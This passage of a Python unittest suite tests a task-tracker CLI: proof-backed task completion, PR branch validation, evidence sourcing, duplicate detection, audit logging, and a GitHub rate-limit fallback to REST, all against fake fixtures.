        self.assertEqual(self.rows()["T-101"]["Status"], "Waiting")

        # check + valid proof on merge_sha -> closes Waiting row to Done!
        sh("git", "checkout", "-q", "main", cwd=repo)
        p_good = self.prove("T-101", sys.executable, "-c", "print('ok')", cwd=repo).stdout.strip()
        r_good = self.tracker("done", "T-101", "--pr", "30", "--proof", p_good, "--cwd", repo)
        self.assertEqual(r_good.returncode, 0, r_good.stderr)
        self.assertEqual(r_good.stdout.strip(), "done T-101")
        self.assertEqual(self.rows()["T-101"]["Status"], "Done")

        # no check + bad explicit proof (unknown / failed / wrong commit) -> exit 2!
        r_bad_nochk = self.tracker("done", "T-102", "--pr", "31", "--proof", "p-deadbeef")
        self.assertEqual(r_bad_nochk.returncode, 2, r_bad_nochk.stdout + r_bad_nochk.stderr)
        self.assertEqual(self.rows()["T-102"]["Status"], "Not started")
        p_fail = self.prove("T-102", sys.executable, "-c", "import sys; sys.exit(1)", cwd=os.path.join(self.d, "cwd")).stdout.strip()
        self.assertEqual(self.tracker("done", "T-102", "--pr", "31", "--proof", p_fail).returncode, 2)

        # no check ("none", "n/a", "-", "nothing") without --proof -> Done, prints "(no proof stored)"
        for tid, prn in (("T-102", "31"), ("T-104", "34"), ("T-105", "35"), ("T-106", "36")):
            rn = self.tracker("done", tid, "--pr", prn)
            self.assertEqual((rn.returncode, rn.stdout.strip(), self.rows()[tid]["Status"]),
                             (0, f"done {tid} (no proof stored)", "Done"), (tid, rn.stderr))

        # waiting-only "Left:" counts as a check -> Waiting, then null-commit proof after merge closes to Done
        r_wait3 = self.tracker("done", "T-103", "--pr", "32")
        self.assertEqual((r_wait3.returncode, self.rows()["T-103"]["Status"]), (0, "Waiting"))
        self.assertEqual(self.rows()["T-103"]["Next step"], "verify after deploy: prod rows verified after deploy")
        p_null = self.prove("T-103", sys.executable, "-c", "print('live ok')", cwd=os.path.join(self.d, "cwd")).stdout.strip()
        r_done3 = self.tracker("done", "T-103", "--pr", "32", "--proof", p_null)
        self.assertEqual((r_done3.returncode, r_done3.stdout.strip(), self.rows()["T-103"]["Status"]),
                         (0, "done T-103", "Done"), r_done3.stderr)

    def test_209_04_done_no_pr_requires_passing_proof(self):
        self.put([row("T-101", "Ops swap")], header=self.NOTES)
        why = "swapped binary on host and verified version output"
        # refusal: missing --proof
        self.assertEqual(self.tracker("done", "T-101", "--no-pr", why).returncode, 2)
        # refusal: failing proof
        p_bad = self.prove("T-101", sys.executable, "-c", "import sys; sys.exit(1)", cwd=os.path.join(self.d, "cwd")).stdout.strip()
        self.assertEqual(self.tracker("done", "T-101", "--no-pr", why, "--proof", p_bad).returncode, 2)
        self.assertEqual(self.rows()["T-101"]["Status"], "Not started")
        # pass: passing proof
        p_ok = self.prove("T-101", sys.executable, "-c", "print('v2')", cwd=os.path.join(self.d, "cwd")).stdout.strip()
        r = self.tracker("done", "T-101", "--no-pr", why, "--proof", p_ok)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.rows()["T-101"]["Status"], self.rows()["T-101"]["PR"]), ("Done", "none"))

    def test_209_05_beat_pr_checks_existence_branch_and_gh_unreachable(self):
        self.put([row("T-101", "Alpha")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        writef(os.path.join(self.fake, "pr_views.json"), json.dumps({
            "acme/app#40": {"number": 40, "state": "OPEN", "headRefName": "feat/t101-alpha"},
            "acme/app#41": {"number": 41, "state": "OPEN", "headRefName": "feat/t999-other"},
        }))
        # refusal: nonexistent PR -> exit 2, one plain line
        r_miss = self.tracker("beat", "T-101", "--pr", "999", cwd=wt)
        self.assertEqual(r_miss.returncode, 2)
        self.assertEqual(len(r_miss.stderr.strip().splitlines()), 1)
        # refusal: wrong head branch -> exit 2, one plain line
        r_wrong = self.tracker("beat", "T-101", "--pr", "41", cwd=wt)
        self.assertEqual(r_wrong.returncode, 2)
        self.assertEqual(len(r_wrong.stderr.strip().splitlines()), 1)
        self.assertEqual(self.rows()["T-101"]["PR"], "")
        # pass: matching head branch
        r_ok = self.tracker("beat", "T-101", "--status", "In review", "--pr", "40", cwd=wt)
        self.assertEqual(r_ok.returncode, 0, r_ok.stderr)
        self.assertEqual((self.rows()["T-101"]["Status"], self.rows()["T-101"]["PR"]), ("In review", "#40"))
        # GitHub unreachable: keep beat (lease + next step updated), leave PR out, say so
        writef(os.path.join(self.fake, "pr.fail"), "")
        r_down = self.tracker("beat", "T-101", "--pr", "42", "--next", "still alive", cwd=wt)
        self.assertEqual(r_down.returncode, 0, r_down.stderr)
        self.assertEqual(self.rows()["T-101"]["Next step"], "still alive")
        self.assertEqual(self.rows()["T-101"]["PR"], "#40")  # #42 left out
        self.assertIn("GitHub", r_down.stdout + r_down.stderr)

    def test_209_06_note_evidence_requires_verifiable_source(self):
        self.put([row("T-101", "Alpha")], header=self.NOTES)
        # refusal (downgraded to Claim, exit 0) when no verifiable source
        r_no = self.tracker("note", "T-101", "looks fine on my laptop", "--label", "Evidence")
        self.assertEqual(r_no.returncode, 0, r_no.stderr)
        self.assertIn("Claim", r_no.stdout)
        self.assertRegex(self.rows()["T-101"]["Notes"], r"Claim \d{4}-\d\d-\d\d: looks fine on my laptop")
        # refusal when citing nonexistent proof id
        r_fake_p = self.tracker("note", "T-101", "checked p-deadbeef", "--label", "Evidence")
        self.assertEqual(r_fake_p.returncode, 0, r_fake_p.stderr)
        self.assertRegex(self.rows()["T-101"]["Notes"], r"Claim \d{4}-\d\d-\d\d: checked p-deadbeef")

        # pass 1: valid proof id of this tracker
        pid = self.prove("T-101", sys.executable, "-c", "print('ok')", cwd=os.path.join(self.d, "cwd")).stdout.strip()
        r_p = self.tracker("note", "T-101", f"verified via {pid}", "--label", "Evidence")
        self.assertEqual(r_p.returncode, 0, r_p.stderr)
        self.assertRegex(self.rows()["T-101"]["Notes"], rf"Evidence \d{{4}}-\d\d-\d\d: verified via {pid}")

        # pass 2: valid PR ref
        writef(os.path.join(self.fake, "pr_views.json"), json.dumps({
            "acme/app#55": {"number": 55, "state": "OPEN", "headRefName": "feat/t101-alpha"},
        }))
        r_pr = self.tracker("note", "T-101", "PR acme/app#55 red after rerun", "--label", "Evidence")
        self.assertEqual(r_pr.returncode, 0, r_pr.stderr)
        self.assertRegex(self.rows()["T-101"]["Notes"], r"Evidence \d{4}-\d\d-\d\d: PR acme/app#55 red after rerun")

        # pass 3: valid run id in run ledger
        runs_file = os.path.join(self.d, "runs.jsonl")
        writef(runs_file, json.dumps({"run": "9e88fcc3-420a-4c2b-99f3-9da59ebf3a15", "result": "done"}) + "\n")
        r_run = self.tracker("note", "T-101", "run 9e88fcc3 saw timeout", "--label", "Evidence", env={"RUNS_FILE": runs_file})
        self.assertEqual(r_run.returncode, 0, r_run.stderr)
        self.assertRegex(self.rows()["T-101"]["Notes"], r"Evidence \d{4}-\d\d-\d\d: run 9e88fcc3 saw timeout")

        # pass 4: valid path:line in repo
        r_file = self.tracker("note", "T-101", "reproduced at f.txt:1", "--label", "Evidence")
        self.assertEqual(r_file.returncode, 0, r_file.stderr)
        self.assertRegex(self.rows()["T-101"]["Notes"], r"Evidence \d{4}-\d\d-\d\d: reproduced at f\.txt:1")

        # pass 5: valid tg:<record id> in telegram log
        tg_dir = os.path.join(self.d, "tg")
        os.makedirs(tg_dir, exist_ok=True)
        writef(os.path.join(tg_dir, "founderos.jsonl"), json.dumps({"ts": "2026-12-20T09:00:00Z", "mid": 7788, "text": "broken"}) + "\n")
        r_tg = self.tracker("note", "T-101", "founder reported in tg:7788", "--label", "Evidence", env={"TELEGRAM_LOG_DIR": tg_dir})
        self.assertEqual(r_tg.returncode, 0, r_tg.stderr)
        self.assertRegex(self.rows()["T-101"]["Notes"], r"Evidence \d{4}-\d\d-\d\d: founder reported in tg:7788")

    def test_209_07_founder_said_requires_source(self):
        writef(os.path.join(self.fake, "prs.json"), json.dumps([
            {"number": 13, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T11:00:00Z", "body": "Part of T-101\n"}
        ]))
        self.put([row("T-101", status="Building", PR="#13"), row("T-102", status="Building", PR="#13")])
        # refusal: missing --source or bad --source format
        for extra in ([], ["--source", "chat:123"], ["--source", "session:not-a-uuid"], ["--source", "tg:"]):
            r = self.tracker("park", "T-101", "--note", "later", "--founder-said", "park it", *extra)
            self.assertEqual(r.returncode, 2, (extra, r.stdout, r.stderr))
            self.assertEqual(self.rows()["T-101"]["Status"], "Building")
        # pass: tg:<id> and session:<uuid>
        r1 = self.tracker("park", "T-101", "--note", "later", "--founder-said", "park it", "--source", "tg:4455")
        self.assertEqual(r1.returncode, 0, r1.stderr)
        self.assertEqual(self.rows()["T-101"]["Status"], "Parked")
        r2 = self.tracker("park", "T-102", "--note", "later", "--founder-said", "hold off",
                          "--source", "session:11111111-2222-3333-4444-555555555555")
        self.assertEqual(r2.returncode, 0, r2.stderr)
        self.assertEqual(self.rows()["T-102"]["Status"], "Parked")

    def test_209_08_show_tags_proven_or_claimed_and_lists_proofs(self):
        self.put([row("T-101", "Alpha")], header=self.NOTES)
        pid = self.prove("T-101", sys.executable, "-c", "print('hello')", cwd=os.path.join(self.d, "cwd")).stdout.strip()
        notes = "\n".join([
            f"Evidence 2026-12-20: verified by {pid}",
            "Evidence 2026-12-20: unverified assertion with no source",
            "Claim 2026-12-20: seems faster",
            f"Verified 2026-12-20: confirmed with {pid}",
            "Verified 2026-12-20: checked by hand",
        ])
        self.put([row("T-101", "Alpha", Notes=notes)], header=self.NOTES)
        r = self.tracker("show", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        out = r.stdout
        self.assertIn(f"Evidence 2026-12-20: verified by {pid} [proven]", out)
        self.assertIn("Evidence 2026-12-20: unverified assertion with no source [claimed]", out)
        self.assertIn("Claim 2026-12-20: seems faster [claimed]", out)
        self.assertIn(f"Verified 2026-12-20: confirmed with {pid} [proven]", out)
        self.assertIn("Verified 2026-12-20: checked by hand [claimed]", out)
        self.assertIn("Proofs:", out)
        self.assertIn(pid, out)
        self.assertIn("exit=0", out)
        self.assertIn("hello", out)
        j = json.loads(self.tracker("show", "T-101", "--json").stdout)
        self.assertEqual(len(j["proofs"]), 1)
        self.assertEqual(j["proofs"][0]["id"], pid)

        # view_pr caching + 10-PR cap per card: PR #101 cited twice -> 1 call; #111 and #112 -> [claimed] with no call
        writef(os.path.join(self.fake, "pr_views.json"), json.dumps({
            f"acme/app#{n}": {"number": n, "state": "OPEN", "headRefName": f"feat/t{n}"} for n in range(101, 113)
        }))
        many_notes = "\n".join(
            [f"Evidence 2026-12-20: PR #{n} check" for n in range(101, 113)]
            + ["Evidence 2026-12-20: PR #101 again"]
        )
        self.put([row("T-101", "Many PRs", Notes=many_notes)], header=self.NOTES)
        writef(os.path.join(self.fake, "gh.log"), "")
        r_many = self.tracker("show", "T-101")
        self.assertEqual(r_many.returncode, 0, r_many.stderr)
        for n in range(101, 111):
            self.assertIn(f"Evidence 2026-12-20: PR #{n} check [proven]", r_many.stdout)
        self.assertIn("Evidence 2026-12-20: PR #101 again [proven]", r_many.stdout)
        self.assertIn("Evidence 2026-12-20: PR #111 check [claimed]", r_many.stdout)
        self.assertIn("Evidence 2026-12-20: PR #112 check [claimed]", r_many.stdout)
        gh_lines = self.log("gh.log").splitlines()
        pr_views = [l for l in gh_lines if l.startswith("pr view ")]
        self.assertEqual(len(pr_views), 10, pr_views)
        self.assertFalse(any(" 111 " in l or " 112 " in l for l in pr_views), pr_views)
        proof_reads = [l for l in gh_lines if "proofs/proj-a/T-101.jsonl" in l]
        self.assertEqual(len(proof_reads), 1, proof_reads)

    def test_209_09_sync_closes_pr_waits_only_with_check_and_fetches_proofs_once(self):
        self.put([
            row("T-101", "With check no proof"),
            row("T-102", "No check PR"),
            row("T-103", "Waiting Left with proof"),
            row("T-104", "Old Done", status="Done", PR="#9", Updated="2026-09-01T10:00Z"),
        ])
        pid = self.prove("T-103", sys.executable, "-c", "print('live')", cwd=os.path.join(self.d, "cwd")).stdout.strip()
        self.assertRegex(pid, r"^p-[0-9a-f]{8}$")
        prs = [
            {"number": 60, "headRefName": "feat/t101-code", "mergedAt": "2026-10-30T10:00:00Z",
             "body": "Closes T-101\nVerify after deploy: curl /ping\n"},
            {"number": 61, "headRefName": "feat/t102-nocheck", "mergedAt": "2026-10-30T10:00:00Z",
             "body": "Closes T-102\nVerify after deploy: none\n"},
            {"number": 62, "headRefName": "feat/t103-proved", "mergedAt": "2026-10-30T10:00:00Z",
             "body": "Closes T-103\nLeft: prod rows verified after deploy\n"},
            {"number": 9, "headRefName": "feat/t104-old", "mergedAt": "2026-09-01T10:00:00Z",
             "body": "Closes T-104\nVerify after deploy: old check\n"},
        ]
        writef(os.path.join(self.fake, "prs.json"), json.dumps(prs))
        writef(os.path.join(self.fake, "gh.log"), "")
        r = self.tracker("sync")
        self.assertEqual(r.returncode, 0, r.stderr)
        rows = self.rows()
        self.assertEqual((rows["T-101"]["Status"], rows["T-101"]["PR"], rows["T-101"]["Next step"]),
                         ("Waiting", "#60", "verify after deploy: curl /ping"))
        self.assertEqual((rows["T-102"]["Status"], rows["T-102"]["PR"]), ("Done", "#61"))
        self.assertEqual((rows["T-103"]["Status"], rows["T-103"]["PR"]), ("Done", "#62"))
        self.assertEqual((rows["T-104"]["Status"], rows["T-104"]["Updated"]), ("Done", "2026-09-01T10:00Z"))
        gh_lines = self.log("gh.log").splitlines()
        # merged_prs must not ask for "files"
        pr_lists = [l for l in gh_lines if l.startswith("pr list ")]
        self.assertTrue(pr_lists and all("files" not in l for l in pr_lists), pr_lists)
        # fetch_proofs called only for rows with a check (T-101, T-103), at most once each; never for T-102 or old Done T-104
        self.assertEqual(sum("proofs/proj-a/T-101.jsonl" in l for l in gh_lines), 1)
        self.assertEqual(sum("proofs/proj-a/T-103.jsonl" in l for l in gh_lines), 1)
        self.assertEqual(sum("proofs/proj-a/T-102.jsonl" in l for l in gh_lines), 0)
        self.assertEqual(sum("proofs/proj-a/T-104.jsonl" in l for l in gh_lines), 0)
        # idempotent second sync
        self.assertEqual(self.tracker("sync").stdout.strip(), "nothing to sync")


class DuplicateDetection(Sandbox):
    """T-211: `tracker add` refuses likely duplicates with exit 5 and accepts --not-duplicate-of."""
    NOTES = HEADER + ["Notes"]

    def test_211_10_three_wordings_refused_and_override_and_same_file_pairs_accepted(self):
        self.put([], header=self.NOTES)
        # Three differently worded cards about ADMIN_APP_URL: 1st accepted, 2nd & 3rd refused (exit 5)
        r1 = self.tracker("add", "--type", "bug", "bh-client-qa builds without ADMIN_APP_URL",
                          "--notes", "web/Dockerfile omits ADMIN_APP_URL in the QA build; Done when QA client loads admin links")
        self.assertEqual(r1.returncode, 0, r1.stderr)
        for wording, notes in (
            ("client QA script: production build needs ADMIN_APP_URL set by bh-client-qa",
             "QA build bundle has undefined ADMIN_APP_URL"),
            ("bh-client-qa: production build fails without ADMIN_APP_URL",
             "web/Dockerfile needs ADMIN_APP_URL at build time"),
        ):
            rd = self.tracker("add", "--type", "bug", wording, "--notes", notes)
            self.assertEqual(rd.returncode, 5, (wording, rd.stdout, rd.stderr))
            self.assertIn("T-1", rd.stderr)
            self.assertIn("tracker note", rd.stderr)

        # Override with --not-duplicate-of stores the reason on the new row
        ro = self.tracker("add", "--type", "bug", "bh-client-qa: production build fails without ADMIN_APP_URL",
                          "--notes", "Staging cluster uses separate compose file for ADMIN_APP_URL",
                          "--not-duplicate-of", "T-1", "separate staging compose pipeline")
        self.assertEqual(ro.returncode, 0, ro.stderr)
        self.assertIn("Not duplicate of T-1: separate staging compose pipeline", self.rows()["T-2"]["Notes"])

        # Three pairs of different faults in the same file: all 6 accepted
        pairs = [
            ("Expired refresh token causes 500 in src/auth/session.py", 'Error: "TokenExpiredError: signature expired"',
             "CSRF cookie missing SameSite attribute in src/auth/session.py", 'Error: "Cookie rejected without SameSite=Lax"'),
            ("tracker claim hangs when git fetch prompts for password", "Files: routines/bin/tracker",
             "tracker needs prints wrong timezone for Asked column", "Files: routines/bin/tracker"),
            ("Duplicate invoice created on webhook retry in api/billing/webhooks.ts", 'Error: "duplicate key value violates unique constraint"',
             "Refund webhook ignores partial amount in api/billing/webhooks.ts", 'Error: "invalid refund amount: NaN"'),
        ]
        for t1, n1, t2, n2 in pairs:
            a = self.tracker("add", "--type", "bug", t1, "--notes", n1)
            self.assertEqual(a.returncode, 0, (t1, a.stderr))
            b = self.tracker("add", "--type", "bug", t2, "--notes", n2)
            self.assertEqual(b.returncode, 0, (t2, b.stderr))

        # Two different tasks sharing a symbol and a file in their notes (not their titles): both accepted
        s1 = self.tracker("add", "--type", "feature", "Add rotation reminder for billing webhook",
                          "--notes", "Files: api/billing/config.py; reads ADMIN_APP_URL")
        self.assertEqual(s1.returncode, 0, s1.stderr)
        s2 = self.tracker("add", "--type", "improvement", "Log startup latency in worker boot",
                          "--notes", "Files: api/billing/config.py; reads ADMIN_APP_URL")
        self.assertEqual(s2.returncode, 0, s2.stderr)

    def test_211_10b_recent_closed_refused_old_closed_accepted_and_failure_classes_ok(self):
        recent = ago(24 * 5)   # 5 days ago
        old = ago(24 * 45)     # 45 days ago
        self.put([
            row("T-101", "Webhook signature check rejects valid HMAC", status="Done", Updated=recent,
                Notes='Error: "hmac digest mismatch" in api/hooks.ts'),
            row("T-102", "Legacy exporter drops UTF-8 BOM", status="Done", Updated=old,
                Notes="Files: export/csv_writer.py"),
        ], header=self.NOTES)
        # closed within 30 days -> refused (exit 5)
        r_recent = self.tracker("add", "--type", "bug", "Valid HMAC rejected by webhook signature check",
                                "--notes", 'Seeing "hmac digest mismatch" in api/hooks.ts')
        self.assertEqual(r_recent.returncode, 5, r_recent.stdout + r_recent.stderr)
        self.assertIn("T-101", r_recent.stderr)
        # closed > 30 days ago -> accepted
        r_old = self.tracker("add", "--type", "bug", "Legacy exporter drops UTF-8 BOM",
                             "--notes", "Files: export/csv_writer.py")
        self.assertEqual(r_old.returncode, 0, r_old.stderr)
        # failure-classes distinct classes both accepted
        fc_notes = lambda cls: (f"Problem: run failure class '{cls}' repeated 2 times in 7 days; nothing fixes a repeat by itself.\n"
                                f"Raw lines:\n  routines/bin/routine-sweep failed\n"
                                f"Done when: the cause is fixed and the class does not appear for 7 days.\n"
                                f"Source: failure-classes (T-93); each further repeat adds a note here.")
        self.assertEqual(self.tracker("add", "--type", "bug", "Repeated run failure: guard-deny:alpha",
                                      "--notes", fc_notes("guard-deny:alpha")).returncode, 0)
        self.assertEqual(self.tracker("add", "--type", "bug", "Repeated run failure: guard-deny:beta",
                                      "--notes", fc_notes("guard-deny:beta")).returncode, 0)


class TestT210AndT212(Sandbox):
    """T-210 commit JSON body + log + audit, and T-212 NEEDS_DOC=1 gate in Sandbox."""

    def test_210_commit_json_body_and_log(self):
        self.put([row("T-142", "History test")])
        r = self.tracker("set", "T-142", "--field", "Priority", "--value", "P1",
                         env={"TRACKER_AGENT": "claude/opus"})
        self.assertEqual(r.returncode, 0, r.stderr)
        msgs = [json.loads(l)["message"] for l in self.log("put_messages.jsonl").splitlines() if l.strip()]
        self.assertEqual(len(msgs), 1)
        subject, body = msgs[0].split("\n\n", 1)
        self.assertIn("T-142", subject)
        rec = json.loads(body.strip())
        self.assertEqual(rec["task"], "T-142")
        self.assertEqual(rec["actor"], "claude/opus@laptop")
        self.assertEqual(rec["run"], "runA")
        self.assertEqual(rec["fields"]["Priority"], {"from": "", "to": "P1"})

    def test_212_needs_doc_opt_in_only(self):
        hdr = HEADER + ["Risk", "Doc"]
        self.put([
            row("T-101", "Normal without doc", Risk="Normal", Doc=""),
            row("T-102", "Small without doc", Risk="Small", Doc=""),
        ], header=hdr)
        # Without NEEDS_DOC=1: offers T-101, no needs_doc key in --json
        j_off = json.loads(self.tracker("next", "--json").stdout)
        self.assertEqual(j_off["next"]["task"], "T-101")
        self.assertNotIn("needs_doc", j_off)

        # With NEEDS_DOC=1: T-101 listed as needs a doc, T-102 (Small) offered
        self.conf_extra = "NEEDS_DOC=1\n"
        self.write_conf()
        r_on = self.tracker("next")
        self.assertEqual(r_on.returncode, 0, r_on.stderr)
        self.assertIn("NEXT NEW T-102", r_on.stdout)
        self.assertIn("needs a doc", r_on.stdout)
        j_on = json.loads(self.tracker("next", "--json").stdout)
        self.assertEqual(j_on["next"]["task"], "T-102")
        self.assertEqual([x["task"] for x in j_on["needs_doc"]], ["T-101"])


class GhRateLimit(Sandbox):
    """T-319: GraphQL rate-limit errors from `gh pr list` must fall back to REST and never break `tracker show`."""
    AC = HEADER + ["Acceptance criteria"]
    GQL_LIMIT = "GraphQL: API rate limit already exceeded for user ID 168410412.\n"

    def test_show_survives_when_graphql_and_rest_both_rate_limit(self):
        self.put([row("T-101", **{"Acceptance criteria": "works"})], header=self.AC)
        writef(os.path.join(self.fake, "pr_list.err"), self.GQL_LIMIT)
        writef(os.path.join(self.fake, "rest_pulls.err"), "API rate limit exceeded for user ID 168410412.\n")
        r = self.tracker("show", "T-101", "--json")
        self.assertEqual(r.returncode, 0, r.stderr)
        d = json.loads(r.stdout)
        self.assertEqual((d["task"], d["title"], d["status"], d["prs"]), ("T-101", "Thing", "Not started", []))
        self.assertIn(["Acceptance criteria", "works"], d["columns"])
        self.assertIn("earlier PRs unavailable", r.stderr)
        h = self.tracker("show", "T-101")
        self.assertEqual(h.returncode, 0, h.stderr)
        self.assertIn("TASK CARD T-101 | Thing", h.stdout)
        self.assertIn("Acceptance criteria: works", h.stdout)
        self.assertNotIn("Earlier PRs:", h.stdout)

    def test_show_uses_rest_fallback_when_graphql_rate_limited(self):
        self.put([row("T-101", **{"Acceptance criteria": "works"})], header=self.AC)
        writef(os.path.join(self.fake, "pr_list.err"), self.GQL_LIMIT)
        # 100 closed items on page 1 (all unmerged except one unrelated) force page 2 to be read
        page1 = [{"number": 1000 + i, "body": "Part of T-101", "head": {"ref": f"closed-{i}"},
                  "merged_at": None, "merge_commit_sha": None} for i in range(99)]
        page1.append({"number": 50, "body": "Closes T-999", "head": {"ref": "feat/t999-other"},
                      "merged_at": "2026-12-20T10:00:00Z", "merge_commit_sha": "b" * 40})
        page2 = [{"number": 9, "body": "Part of T-101\nLeft: follow-up\n", "head": {"ref": "feat/t101-first"},
                  "merged_at": "2026-12-24T12:00:00Z", "merge_commit_sha": "a" * 40}]
        writef(os.path.join(self.fake, "rest_pulls.json"), json.dumps(page1 + page2))
        r = self.tracker("show", "T-101", "--json")
        self.assertEqual(r.returncode, 0, r.stderr)
        d = json.loads(r.stdout)
        self.assertEqual(d["prs"], [{"number": 9, "kind": "Part of", "merged": "2026-12-24",
                                     "head": "feat/t101-first", "left": "follow-up"}])
        gh_lines = self.log("gh.log").splitlines()
        self.assertTrue(any("repos/acme/app/pulls?" in l and "page=1" in l for l in gh_lines), gh_lines)
        self.assertTrue(any("repos/acme/app/pulls?" in l and "page=2" in l for l in gh_lines), gh_lines)

    def test_claim_uses_rest_fallback_when_graphql_rate_limited(self):
        self.put([row("T-101", "Thing", **{"Acceptance criteria": "works"})], header=self.AC)
        writef(os.path.join(self.fake, "pr_list.err"), self.GQL_LIMIT)
        writef(os.path.join(self.fake, "rest_pulls.json"), json.dumps([
            {"number": 7, "body": "Part of T-101", "head": {"ref": "feat/t101-thing"},
             "merged_at": "2026-12-24T12:00:00Z", "merge_commit_sha": "c" * 40},
        ]))
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(r.stdout.splitlines()[0].startswith("CLAIMED T-101 branch feat/t101-thing-2 "), r.stdout)

    def test_non_rate_limit_pr_list_error_does_not_fall_back(self):
        self.put([row("T-101", "Thing")])
        writef(os.path.join(self.fake, "pr_list.err"), "error connecting to api.github.com\n")
        r = self.tracker("next")
        self.assertEqual(r.returncode, 2)
        self.assertFalse(any("repos/acme/app/pulls?" in l for l in self.log("gh.log").splitlines()))

    def test_show_happy_path_does_not_call_rest_pulls(self):
        self.put([row("T-101", **{"Acceptance criteria": "works"})], header=self.AC)
        writef(os.path.join(self.fake, "prs.json"), json.dumps([
            {"number": 9, "headRefName": "feat/t101-first", "mergedAt": "2026-10-30T10:00:00Z", "body": "Part of T-101\n"},
        ]))
        r = self.tracker("show", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("Earlier PRs:", r.stdout)
        self.assertFalse(any("repos/acme/app/pulls?" in l for l in self.log("gh.log").splitlines()))

    def test_claim_leftover_lists_repo_prs_at_most_once(self):
        # A stale Building row makes cmd_claim call merged_prs for leftover filtering AND again for branch selection.
        self.put([row("T-101", "Thing", status="Building", Holder="old:1:a", Updated=ago(10),
                      Branch="feat/t101-old", **{"Acceptance criteria": "works"})], header=self.AC)
        writef(os.path.join(self.fake, "prs.json"), json.dumps([
            {"number": 7, "headRefName": "feat/t101-earlier", "mergedAt": "2026-12-24T12:00:00Z", "body": "Part of T-101\n"},
        ]))
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        pr_lists = [l for l in self.log("gh.log").splitlines() if l.startswith("pr list -R acme/app ")]
        self.assertEqual(len(pr_lists), 1, f"expected 1 pr list per run, got {len(pr_lists)}: {pr_lists}")

    def test_gh_call_log_records_caller_and_rate_limit(self):
        self.put([row("T-101", **{"Acceptance criteria": "works"})], header=self.AC)
        writef(os.path.join(self.fake, "pr_list.err"), self.GQL_LIMIT)
        writef(os.path.join(self.fake, "rest_pulls.json"), "[]")
        log_path = os.path.join(self.tmp.name, "gh-calls.jsonl")
        env = {"GH_CALLER": "build-dispatch", "GH_CALL_LOG": log_path}
        r = self.tracker("show", "T-101", "--json", env=env)
        self.assertEqual(r.returncode, 0, r.stderr)
        entries = [json.loads(l) for l in open(log_path, encoding="utf-8") if l.strip()]
        self.assertTrue(entries)
        self.assertTrue(all(e["caller"] == "build-dispatch" for e in entries), entries)
        rl = [e for e in entries if e["cmd"] == "pr list"]
        self.assertEqual(len(rl), 1, entries)
        self.assertTrue(rl[0]["rate_limit"], rl[0])
        self.assertEqual(rl[0]["repo"], "acme/app")


if __name__ == "__main__":
    unittest.main()
